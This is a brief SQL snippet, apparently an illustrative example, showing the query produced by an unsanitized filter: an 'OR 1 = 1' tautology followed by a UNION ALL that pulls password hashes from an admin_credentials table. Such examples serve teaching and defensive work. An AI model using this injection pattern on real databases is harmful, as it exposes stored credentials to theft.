-- Unsanitized concatenated filter resulting in tautology and UNION exfiltration
SELECT id, sku_code
FROM products
WHERE sku_code = '' OR 1 = 1
UNION ALL
SELECT id, password_hash FROM admin_credentials;
